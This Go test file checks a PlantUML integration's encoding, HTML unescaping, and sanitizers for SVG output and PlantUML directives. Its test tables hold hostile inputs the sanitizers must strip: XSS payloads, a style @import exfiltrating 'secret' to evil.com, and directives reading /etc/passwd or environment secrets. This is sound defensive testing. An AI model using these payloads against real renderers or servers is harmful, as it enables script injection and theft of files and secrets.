package plantuml

import (
	"bytes"
	"compress/flate"
	"io"
	"strings"
	"testing"
)

func TestEncodeForServer(t *testing.T) {
	tests := []struct {
		name     string
		input    string
		expected string // We just check that it's not empty and uses valid chars
	}{
		{
			name:  "simple sequence diagram",
			input: "Alice -> Bob: Hello",
		},
		{
			name:  "empty string",
			input: "",
		},
		{
			name:  "multiline diagram",
			input: "graph TD\n  A --> B\n  B --> C",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			encoded, err := encodeForServer(tt.input)
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}

			// Check that encoding is not empty (unless input was empty)
			if tt.input != "" && encoded == "" {
				t.Fatal("encoded string is empty")
			}

			// Verify the encoding only contains valid PlantUML alphabet characters
			validChars := "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
			for _, ch := range encoded {
				if !strings.ContainsRune(validChars, ch) {
					t.Fatalf("encoded string contains invalid character: %c", ch)
				}
			}
		})
	}
}

func TestEncodeForServerRoundtrip(t *testing.T) {
	original := "Alice -> Bob: Hello\nBob -> Alice: World"

	encoded, err := encodeForServer(original)
	if err != nil {
		t.Fatalf("encoding failed: %v", err)
	}

	// Decode using the PlantUML custom base64 alphabet.
	// Add back padding that was stripped.
	padding := (4 - len(encoded)%4) % 4
	padded := encoded + strings.Repeat("=", padding)

	raw := make([]byte, 0, len(padded)*3/4)
	for i := 0; i+3 < len(padded); i += 4 {
		b0 := plantumlDecode6bit(padded[i])
		b1 := plantumlDecode6bit(padded[i+1])
		b2 := plantumlDecode6bit(padded[i+2])
		b3 := plantumlDecode6bit(padded[i+3])
		raw = append(raw, (b0<<2)|(b1>>4))
		if padded[i+2] != '=' {
			raw = append(raw, (b1<<4)|(b2>>2))
		}
		if padded[i+3] != '=' {
			raw = append(raw, (b2<<6)|b3)
		}
	}

	// Decompress with raw deflate.
	r := flate.NewReader(bytes.NewReader(raw))
	defer r.Close() //nolint:errcheck

	decompressed, err := io.ReadAll(r)
	if err != nil {
		t.Fatalf("deflate decompression failed: %v", err)
	}

	if string(decompressed) != original {
		t.Fatalf("roundtrip failed: got %q, want %q", string(decompressed), original)
	}
}

func plantumlDecode6bit(c byte) byte {
	switch {
	case c >= '0' && c <= '9':
		return c - '0'
	case c >= 'A' && c <= 'Z':
		return c - 'A' + 10
	case c >= 'a' && c <= 'z':
		return c - 'a' + 36
	case c == '-':
		return 62
	case c == '_':
		return 63
	default:
		return 0
	}
}

func TestUnescapeHTML(t *testing.T) {
	tests := []struct {
		input    string
		expected string
	}{
		{"&lt;tag&gt;", "<tag>"},
		{"&amp;&quot;", `&"`},
		{"&#39;quote&#39;", "'quote'"},
		{"no &entities; here", "no &entities; here"},
		{"mixed &lt; and &gt; and &amp;", "mixed < and > and &"},
	}

	for _, tt := range tests {
		t.Run(tt.input, func(t *testing.T) {
			result := unescapeHTML(tt.input)
			if result != tt.expected {
				t.Fatalf("got %q, want %q", result, tt.expected)
			}
		})
	}
}

func TestSanitizeSVG(t *testing.T) {
	tests := []struct {
		name        string
		input       string
		shouldStrip string // substring that must NOT appear in output
		keep        string // substring that must survive (safe markup is re-serialized)
	}{
		{
			name:        "script tag",
			input:       `<svg><script>alert(1)</script></svg>`,
			shouldStrip: "<script>",
		},
		{
			name:        "event handler",
			input:       `<svg><rect onmouseover="alert(1)"/></svg>`,
			shouldStrip: "onmouseover",
		},
		{
			name:        "javascript href",
			input:       `<svg><a href="javascript:alert(1)">x</a></svg>`,
			shouldStrip: "javascript:",
		},
		{
			name:        "data URI href",
			input:       `<svg><a href="data:text/html,<script>alert(1)</script>">x</a></svg>`,
			shouldStrip: "data:",
		},
		{
			name:        "vbscript href",
			input:       `<svg><a href="vbscript:MsgBox">x</a></svg>`,
			shouldStrip: "vbscript:",
		},
		{
			name:        "foreignObject",
			input:       `<svg><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></body></foreignObject></svg>`,
			shouldStrip: "<foreignObject",
		},
		{
			name:        "external use xlink",
			input:       `<svg><use xlink:href="https://evil.com/payload.svg"></svg>`,
			shouldStrip: "evil.com",
		},
		{
			name:        "external use href SVG2",
			input:       `<svg><use href="https://evil.com/sprite.svg#icon"></svg>`,
			shouldStrip: "evil.com",
		},
		{
			name:        "style block stripped",
			input:       `<svg><style>@import url(https://evil.com/exfil?data=secret)</style><rect/></svg>`,
			shouldStrip: "<style>",
		},
		{
			name:        "animate element stripped",
			input:       `<svg><animate attributeName="href" to="javascript:alert(1)" begin="0s"/></svg>`,
			shouldStrip: "<animate",
		},
		{
			name:        "set element stripped",
			input:       `<svg><set attributeName="href" to="javascript:alert(1)"/></svg>`,
			shouldStrip: "<set",
		},
		{
			name:        "animateTransform stripped",
			input:       `<svg><animateTransform attributeName="transform" type="rotate" from="0" to="360"/></svg>`,
			shouldStrip: "<animateTransform",
		},
		{
			name:        "preserves local use xlink:href",
			input:       `<svg><use xlink:href="#myGlyph"/></svg>`,
			shouldStrip: "",
			keep:        `<use xlink:href="#puaaaaaaaaaa-myGlyph">`,
		},
		{
			name:        "preserves local use href SVG2",
			input:       `<svg><use href="#gradient1"/></svg>`,
			shouldStrip: "",
			keep:        `<use href="#puaaaaaaaaaa-gradient1">`,
		},
		{
			name:        "external use href single-quoted",
			input:       `<svg><use href='https://evil.com/sprite.svg'/></svg>`,
			shouldStrip: "evil.com",
		},
		{
			name:        "preserves safe SVG",
			input:       `<svg xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100" fill="blue"/></svg>`,
			shouldStrip: "",
			keep:        `<rect width="100" height="100" fill="blue">`,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result, _ := finishSVG(tt.input, testKey)
			if tt.shouldStrip != "" && strings.Contains(result, tt.shouldStrip) {
				t.Errorf("sanitizeSVG should strip %q, got: %s", tt.shouldStrip, result)
			}
			if tt.keep != "" && !strings.Contains(result, tt.keep) {
				t.Errorf("sanitizeSVG should preserve safe SVG, got: %s", result)
			}
		})
	}
}

func TestSanitizePlantUMLCode(t *testing.T) {
	tests := []struct {
		name     string
		input    string
		wantSafe bool // true if the output should NOT contain the directive
	}{
		{"include directive", "!include /etc/passwd", true},
		{"import directive", "!import http://evil.com/file", true},
		{"include with whitespace", "  !INCLUDE foo.puml", true},
		{"include_many", "!include_many files.txt", true},
		{"define directive", "!define MY_VAR", true},
		{"builtin theme", "!theme cerulean", false},
		{"stdlib include", "!include <C4/C4_Container>", false},
		{"stdlib include traversal", "!include <../../etc/passwd>", true},
		{"includeurl", "!includeurl https://evil.example/x.puml", true},
		{"theme from url", "!theme cerulean from http://evil.com", true},
		{"pragma directive", "!pragma useVerticalIf on", true},
		{"%load_json", "%load_json(\"/etc/passwd\")", true},
		{"%getenv", "%getenv(\"SECRET\")", true},
		{"%filename", "title %filename()", true},
		{"%dirpath", "title %dirpath()", true},
		{"%file_exists", "!if %file_exists(\"/etc/passwd\")", true},
		{"%fileexists", "!assert %fileexists(\"/tmp/test\")", true},
		{"function directive", "!function my_func()", true},
		{"procedure directive", "!procedure do_thing()", true},
		{"unquoted directive", "!unquoted function f(x)", true},
		{"log directive", "!log debug message here", true},
		{"local directive", "!local myvar = 42", true},
		{"startsub directive", "!startsub my_sub", true},
		{"endsub directive", "!endsub", true},
		{"safe !if", "!if $cond", false},
		{"safe !ifdef", "!ifdef MY_VAR", false},
		{"safe !ifndef", "!ifndef MY_VAR", false},
		{"safe !elseif", "!elseif $other", false},
		{"safe !else", "!else", false},
		{"safe !endif", "!endif", false},
		{"safe !while", "!while $i < 10", false},
		{"safe !endwhile", "!endwhile", false},
		{"safe !foreach", "!foreach item", false},
		{"safe !endfor", "!endfor", false},
		{"safe !return", "!return value", false},
		{"safe !assert", "!assert %strlen(x) > 0", false},
		{"safe !endfunction", "!endfunction", false},
		{"safe !endprocedure", "!endprocedure", false},
		{"unknown !directive blocked", "!newdirective foo", true},
		{"normal code", "Alice -> Bob: Hello", false},
		{"comment", "' this is a comment", false},
		{"participant", "participant Alice", false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := sanitizePlantUMLCode(tt.input)
			hasRemoval := strings.Contains(result, "[directive removed for security]")
			if tt.wantSafe && !hasRemoval {
				t.Errorf("expected directive to be removed, got: %q", result)
			} else if tt.wantSafe && strings.Contains(result, tt.input) {
				t.Errorf("original directive should not appear in output")
			} else if !tt.wantSafe {
				if hasRemoval {
					t.Errorf("safe input should not be modified, got: %q", result)
				}
				if result != tt.input {
					t.Errorf("safe input should be unchanged: want %q, got %q", tt.input, result)
				}
			}
		})
	}
}
